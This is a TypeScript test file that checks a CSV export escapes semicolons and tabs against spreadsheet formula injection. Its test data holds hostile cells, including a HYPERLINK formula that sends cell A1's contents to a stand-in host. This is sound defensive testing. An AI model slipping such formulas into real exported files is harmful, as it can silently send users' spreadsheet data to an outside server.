import { describe, expect, it } from 'vitest';
import { csvField } from '../src/features/export';

/*
 * Review IP-5: spreadsheets in many continental locales split a double-clicked CSV file on `;`
 * (and some on a tab). A text cell must stay one cell whatever the separator is, so no part of it
 * can start a new cell with a formula.
 */

/** Splits one CSV line on `sep` as a spreadsheet does: quoted text is one cell. */
function cellsOf(line: string, sep: string): string[] {
  const cells: string[] = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < line.length; i += 1) {
    const c = line.charAt(i);
    if (quoted && c === '"' && line.charAt(i + 1) === '"') {
      cell += '"';
      i += 1;
    } else if (c === '"') quoted = !quoted;
    else if (c === sep && !quoted) {
      cells.push(cell);
      cell = '';
    } else cell += c;
  }
  cells.push(cell);
  return cells;
}

describe('csv cells under other separators (IP-5)', () => {
  const hostile = [
    'x;=HYPERLINK("https://example.invalid/?"&A1,"Receipt")',
    'Lunch;+1+1',
    'Taxi;-2+3',
    'Rent;@SUM(1)',
    'Gas\t=1+1',
  ];

  it('quotes a cell that holds a semicolon or a tab, so it stays one cell', () => {
    for (const text of hostile) {
      const line = ['Ana', csvField(text), '12.50'].join(',');
      for (const sep of [',', ';', '\t']) {
        const cells = cellsOf(line, sep);
        const starts = cells.map((c) => c.charAt(0));
        expect(starts.filter((s) => ['=', '+', '-', '@'].includes(s))).toEqual([]);
      }
      expect(cellsOf(line, ',')[1]).toBe(text);
    }
  });

  it('leaves a plain cell unquoted', () => {
    expect(csvField('Groceries and milk')).toBe('Groceries and milk');
    expect(csvField('a;b')).toBe('"a;b"');
    expect(csvField('a\tb')).toBe('"a\tb"');
  });
});
